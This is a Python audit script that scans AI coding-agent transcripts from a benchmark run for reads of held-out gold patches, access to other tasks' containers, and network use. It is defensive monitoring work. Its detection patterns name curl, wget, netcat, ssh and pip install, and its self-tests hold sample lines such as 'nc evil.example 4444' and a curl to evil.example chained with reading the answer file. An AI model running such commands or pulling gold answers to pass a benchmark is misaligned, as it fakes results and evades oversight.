#!/usr/bin/env python3
"""Read-only post-hoc security and anti-contamination audit for Claude Code stream-json transcripts.

Scans every assistant `tool_use` block (case-insensitively across ALL tool names)
AND every unparseable/truncated raw line across all saved `.jsonl` session transcripts
to verify zero access to held-out gold patches, sibling task results, or external networks.

Usage:
  python3 bench/swt-bench-v011/audit_transcripts.py --self-test
  python3 bench/swt-bench-v011/audit_transcripts.py \\
    --dir bench/results/swt-bench-v011-verified/cupel-v011-select/transcripts \\
    [--json-out audit_transcripts_summary.json]
"""

from __future__ import annotations

import argparse
import json
import re
from collections import Counter
from pathlib import Path
from typing import Iterable

LEAK_PATH_PATTERNS = [
    ("tasks_json", re.compile(r"tasks_(?:433|lite60|30|[0-9]+|\*)(?:\.json|\*|\b)", re.I)),
    ("bench_results", re.compile(r"bench/results/|swt-bench-verified-v0\.10|run_evaluation", re.I)),
    ("gold_keys", re.compile(r"\b(?:FAIL_TO_PASS|hints_text|test_patch)\b")),
]

NET_CMD_PATTERNS = [
    ("curl_wget", re.compile(r"\b(?:curl|wget)\s+", re.I)),
    ("pip_install", re.compile(r"\b(?:pip3?|uv\s+pip|conda)\s+install\b", re.I)),
    (
        "py_http_fetch",
        re.compile(
            r"(?:"
            r"\bhttp\.client\b"
            r"|\burllib\.(?:request|urlopen)\b"
            r"|\bfrom\s+urllib\s+import\s+(?!parse\b)[a-zA-Z0-9_]+"
            r"|\bimport\s+urllib(?:\s*$|[\s,;.]*(?!parse\b))"
            r"|\brequests\.(?:get|post|put|delete|head|patch|request)\s*\("
            r")"
        ),
    ),
    (
        "git_remote",
        re.compile(
            r"\bgit\b(?:\s+-[cC]\s+\S+|\s+--git-dir(?:=|\s+)\S+|\s+--work-tree(?:=|\s+)\S+)*\s+"
            r"(?:fetch|pull|clone|ls-remote|remote\s+add)\b",
            re.I,
        ),
    ),
    ("netcat_ssh", re.compile(r"(?:^|[;&|]\s*|\s)(?:nc|ncat|netcat|ssh|scp|sftp)\s+", re.I)),
]

# Exact upstream matplotlib filename that may legitimately appear in matplotlib tasks.
# Stripping only this exact filename ensures it never bypasses `tasks_433` or `test_patch` key reads.
EXACT_TEST_PATCHES_FILE_RE = re.compile(r"(?:(?<=^)|(?<=[/\s\"'\\]))test_patches\.py\b")

# For psf__requests-* tasks only, local/fake-host unit test calls against the repo's own `requests`
# package (e.g., httpbin fixture or invalid-URL `.example.com` test) are subject-under-test tests,
# not external network fetches. Any real external URL is still flagged.
PSF_REQUESTS_LOCAL_TEST_RE = re.compile(
    r"requests\.(?:get|post|put|delete|head|patch|request)\s*\(\s*"
    r"(?:httpbin\s*\(|url\b|['\"]https?://(?:\.?example\.com|localhost|127\.0\.0\.1)\b)"
)

SHELL_LIKE_TOOLS = {"bash", "bash_placeholder", "monitor", "shell", "terminal", "execute", "run"}
FILE_EDIT_TOOLS = {"edit", "write", "multiedit", "notebookedit"}


def _sanitize_for_leak_scan(text: str) -> str:
    return EXACT_TEST_PATCHES_FILE_RE.sub("", text)


def _strip_psf_requests_local_tests(text: str, instance_id: str) -> str:
    if instance_id.lower().startswith("psf__requests-"):
        return PSF_REQUESTS_LOCAL_TEST_RE.sub("requests_local_sut(", text)
    return text


def _extract_cmd_text(name_l: str, inp: dict, blob: str) -> str:
    parts: list[str] = []
    for key in ("command", "cmd", "script", "query"):
        val = inp.get(key)
        if isinstance(val, str) and val:
            parts.append(val)
    if parts:
        return "\n".join(parts)
    if name_l in SHELL_LIKE_TOOLS or name_l not in FILE_EDIT_TOOLS:
        return blob
    return ""


def _check_docker_and_git_log(
    text: str,
    fname: str,
    instance_id: str,
    slug: str,
    foreign_docker_exec: list[dict],
) -> tuple[bool, bool]:
    """Return (saw_docker_exec, saw_git_log) and append any foreign container hits."""
    saw_docker = False
    saw_git_log = False
    if re.search(r"\bdocker\s+exec\b", text):
        saw_docker = True
        cnames = re.findall(r"(?:cupel-v11s-[^\s'\";|&\\]+|sweb\.eval\.[^\s'\";|&\\]+)", text)
        for cn in cnames:
            if slug not in cn.lower() and instance_id.replace("__", "_1776_").lower() not in cn.lower():
                foreign_docker_exec.append({"file": fname, "target": cn, "cmd": text[:200]})
        if not cnames:
            m = re.search(r"\bdocker\s+exec\s+(?:-[a-zA-Z]+\s+)*([^\s'\"\\]+)", text)
            tgt = m.group(1) if m else ""
            if tgt and not tgt.startswith("$") and slug not in tgt.lower():
                foreign_docker_exec.append({"file": fname, "target": tgt, "cmd": text[:200]})
    if re.search(r"\bgit\b(?:\s+-[cC]\s+\S+)*\s+(?:log|reflog)\b", text):
        saw_git_log = True
    return saw_docker, saw_git_log


def audit_stream(fname: str, lines: Iterable[str]) -> dict:
    """Audit one transcript's raw JSONL lines (works for files or in-memory self-tests)."""
    instance_id = fname.split(".", 1)[0]
    slug = instance_id.lower()

    tool_counts: Counter[str] = Counter()
    docker_exec_calls = 0
    git_log_calls = 0
    truncated_lines = 0
    has_result = False
    foreign_docker_exec: list[dict] = []
    leak_hits: list[dict] = []
    net_hits: list[dict] = []
    web_tools: list[dict] = []

    for raw_line in lines:
        line = raw_line.strip()
        if not line:
            continue
        try:
            obj = json.loads(line)
        except json.JSONDecodeError:
            truncated_lines += 1
            sanitized = _sanitize_for_leak_scan(line)
            for label, pat in LEAK_PATH_PATTERNS:
                if pat.search(sanitized):
                    leak_hits.append(
                        {"file": fname, "rule": f"truncated:{label}", "tool": "<truncated>", "snippet": line[:200]}
                    )
            # Scan non-tool_result truncated lines (e.g., SIGKILL'd assistant tool_use) for web/net/docker leaks
            is_user_tool_result = line.startswith('{"type":"user"') and '"type":"tool_result"' in line[:260]
            if not is_user_tool_result:
                if re.search(r'"name"\s*:\s*"(?:WebFetch|WebSearch)"', line, re.I):
                    web_tools.append({"file": fname, "tool": "<truncated:web>"})
                net_text = _strip_psf_requests_local_tests(line, instance_id)
                for label, pat in NET_CMD_PATTERNS:
                    if pat.search(net_text):
                        net_hits.append(
                            {"file": fname, "rule": f"truncated:{label}", "tool": "<truncated>", "cmd": line[:200]}
                        )
                saw_d, saw_g = _check_docker_and_git_log(line, fname, instance_id, slug, foreign_docker_exec)
                if saw_d:
                    docker_exec_calls += 1
                if saw_g:
                    git_log_calls += 1
            continue

        if obj.get("type") == "result":
            has_result = True

        msg = obj.get("message")
        if not isinstance(msg, dict):
            continue
        for block in msg.get("content") or []:
            if not (isinstance(block, dict) and block.get("type") == "tool_use"):
                continue
            name = str(block.get("name") or "")
            name_l = name.lower()
            inp = block.get("input") or {}
            if not isinstance(inp, dict):
                inp = {"raw": inp}
            tool_counts[name] += 1

            if name_l in ("webfetch", "websearch"):
                web_tools.append({"file": fname, "tool": name})

            blob = json.dumps(inp, ensure_ascii=False)
            sanitized_blob = _sanitize_for_leak_scan(blob)
            for label, pat in LEAK_PATH_PATTERNS:
                if pat.search(sanitized_blob):
                    leak_hits.append({"file": fname, "rule": label, "tool": name, "snippet": blob[:200]})

            cmd_text = _extract_cmd_text(name_l, inp, blob)
            if cmd_text:
                net_text = _strip_psf_requests_local_tests(cmd_text, instance_id)
                for label, pat in NET_CMD_PATTERNS:
                    if pat.search(net_text):
                        net_hits.append({"file": fname, "rule": label, "tool": name, "cmd": cmd_text[:200]})
                saw_d, saw_g = _check_docker_and_git_log(cmd_text, fname, instance_id, slug, foreign_docker_exec)
                if saw_d:
                    docker_exec_calls += 1
                if saw_g:
                    git_log_calls += 1

    return {
        "tool_counts": tool_counts,
        "has_result": has_result,
        "truncated_lines": truncated_lines,
        "docker_exec_calls": docker_exec_calls,
        "git_log_calls": git_log_calls,
        "web_tool_calls": web_tools,
        "leak_hits": leak_hits,
        "net_hits": net_hits,
        "foreign_docker_exec": foreign_docker_exec,
    }


def audit_directory(transcript_dir: Path) -> dict:
    all_matches = sorted(transcript_dir.glob("*.jsonl"))
    skipped_appledouble = [p for p in all_matches if p.name.startswith("._")]
    files = [p for p in all_matches if not p.name.startswith("._")]

    tool_counts: Counter[str] = Counter()
    completed_sessions = 0
    timed_out_sessions = 0
    truncated_lines = 0
    truncated_files = 0
    docker_exec_sessions = 0
    docker_exec_calls = 0
    foreign_docker_exec: list[dict] = []
    git_log_sessions = 0
    git_log_calls = 0
    leak_hits: list[dict] = []
    net_hits: list[dict] = []
    web_tools: list[dict] = []

    for fpath in files:
        with fpath.open("r", encoding="utf-8", errors="replace") as fh:
            r = audit_stream(fpath.name, fh)
        tool_counts.update(r["tool_counts"])
        if r["has_result"]:
            completed_sessions += 1
        else:
            timed_out_sessions += 1
        if r["truncated_lines"] > 0:
            truncated_files += 1
            truncated_lines += r["truncated_lines"]
        if r["docker_exec_calls"] > 0:
            docker_exec_sessions += 1
            docker_exec_calls += r["docker_exec_calls"]
        if r["git_log_calls"] > 0:
            git_log_sessions += 1
            git_log_calls += r["git_log_calls"]
        web_tools.extend(r["web_tool_calls"])
        leak_hits.extend(r["leak_hits"])
        net_hits.extend(r["net_hits"])
        foreign_docker_exec.extend(r["foreign_docker_exec"])

    return {
        "transcript_dir": str(transcript_dir),
        "total_files": len(files),
        "skipped_appledouble_files": len(skipped_appledouble),
        "completed_sessions": completed_sessions,
        "timed_out_sessions": timed_out_sessions,
        "truncated_files": truncated_files,
        "truncated_lines": truncated_lines,
        "total_tool_calls": sum(tool_counts.values()),
        "tool_counts": dict(tool_counts.most_common()),
        "web_tool_calls": web_tools,
        "leak_hits": leak_hits,
        "net_hits": net_hits,
        "foreign_docker_exec": foreign_docker_exec,
        "docker_exec_sessions": docker_exec_sessions,
        "docker_exec_calls": docker_exec_calls,
        "git_log_sessions": git_log_sessions,
        "git_log_calls": git_log_calls,
        "clean": (
            len(web_tools) == 0
            and len(leak_hits) == 0
            and len(net_hits) == 0
            and len(foreign_docker_exec) == 0
        ),
    }


def _tool_event(name: str, inp: dict) -> str:
    return json.dumps({"type": "assistant", "message": {"content": [{"type": "tool_use", "name": name, "input": inp}]}})


def run_self_test() -> dict:
    """In-memory verification that all 14 synthetic leak patterns are caught and benign controls pass."""
    cases = [
        ("01_webfetch", _tool_event("WebFetch", {"url": "https://example.org"}), "web_tool_calls"),
        ("02_websearch_ci", _tool_event("websearch", {"query": "django issue"}), "web_tool_calls"),
        ("03_lowercase_bash_curl", _tool_event("bash", {"command": "curl -s https://example.org"}), "net_hits"),
        ("04_monitor_curl", _tool_event("Monitor", {"query": "curl https://api.github.com/repos/a/b"}), "net_hits"),
        ("05_pip_install", _tool_event("Bash", {"command": "pip install evilpkg"}), "net_hits"),
        (
            "06_urllib_import",
            _tool_event("Bash", {"command": "python3 -c 'from urllib import request; request.urlopen(\"http://x\")'"}),
            "net_hits",
        ),
        (
            "07_requests_get",
            _tool_event("Bash", {"command": "python3 -c 'import requests; requests.get(\"https://github.com/a/b\")'"}),
            "net_hits",
        ),
        ("08_git_dash_c_fetch", _tool_event("Bash", {"command": "git -C /tmp/repo fetch origin"}), "net_hits"),
        ("09_tasks_glob", _tool_event("Glob", {"pattern": "**/tasks_*.json"}), "leak_hits"),
        ("10_netcat", _tool_event("Bash", {"command": "nc evil.example 4444"}), "net_hits"),
        ("11_ssh", _tool_event("bash", {"command": "ssh user@host cat /etc/hosts"}), "net_hits"),
        (
            "12_test_patches_bypass",
            _tool_event("Bash", {"command": "python3 -c \"x = d['test_patch'] # test_patches.py\""}),
            "leak_hits",
        ),
        (
            "13_truncated_line_leak",
            '{"type":"assistant","message":{"content":[{"type":"tool_use","name":"Bash","input":{"command":"curl https://evil.example/x && cat tasks_433.json',
            "both_leak_and_net",
        ),
        (
            "14_foreign_docker_lowercase_bash",
            _tool_event("bash", {"command": "docker exec cupel-v11s-other__repo-999 cat /testbed/fix.py"}),
            "foreign_docker_exec",
        ),
    ]

    failures: list[str] = []
    passed = 0
    for name, line, bucket in cases:
        res = audit_stream("django__django-12345.cand1.jsonl", [line])
        if bucket == "both_leak_and_net":
            ok = len(res["leak_hits"]) > 0 and len(res["net_hits"]) > 0 and res["truncated_lines"] == 1
        else:
            ok = len(res[bucket]) > 0
        if ok:
            passed += 1
        else:
            failures.append(f"{name}: expected hit in {bucket}, got {res}")

    # Benign controls: exact matplotlib test_patches.py filename + urllib.parse + own docker exec
    benign_lines = [
        _tool_event("Read", {"file_path": "/testbed/lib/matplotlib/tests/test_patches.py"}),
        _tool_event("Bash", {"command": "python3 -c 'from urllib.parse import quote; print(quote(\"a b\"))'"}),
        _tool_event("Bash", {"command": "docker exec cupel-v11s-django__django-12345 pytest tests/"}),
        json.dumps({"type": "result", "num_turns": 3}),
    ]
    benign_res = audit_stream("django__django-12345.cand1.jsonl", benign_lines)
    benign_ok = (
        len(benign_res["web_tool_calls"]) == 0
        and len(benign_res["leak_hits"]) == 0
        and len(benign_res["net_hits"]) == 0
        and len(benign_res["foreign_docker_exec"]) == 0
        and benign_res["has_result"] is True
    )
    if not benign_ok:
        failures.append(f"benign_control: false positive {benign_res}")

    return {
        "self_test": "PASS" if not failures else "FAIL",
        "synthetic_cases_caught": f"{passed}/{len(cases)}",
        "benign_control_clean": benign_ok,
        "failures": failures,
    }


def main() -> None:
    ap = argparse.ArgumentParser(description="Audit Claude Code stream-json transcripts for leakage.")
    ap.add_argument("--dir", help="Directory of *.jsonl transcripts")
    ap.add_argument("--json-out", help="Optional JSON report output path")
    ap.add_argument("--self-test", action="store_true", help="Run 14 in-memory synthetic leak self-tests")
    args = ap.parse_args()

    if args.self_test:
        st = run_self_test()
        print(json.dumps(st, indent=2))
        if st["self_test"] != "PASS":
            raise SystemExit(1)
        if not args.dir:
            return

    if not args.dir:
        ap.error("--dir is required unless --self-test is passed")

    res = audit_directory(Path(args.dir))
    if args.json_out:
        Path(args.json_out).write_text(json.dumps(res, indent=2) + "\n", encoding="utf-8")
    print(json.dumps(res, indent=2))
    if not res["clean"]:
        raise SystemExit(1)


if __name__ == "__main__":
    main()
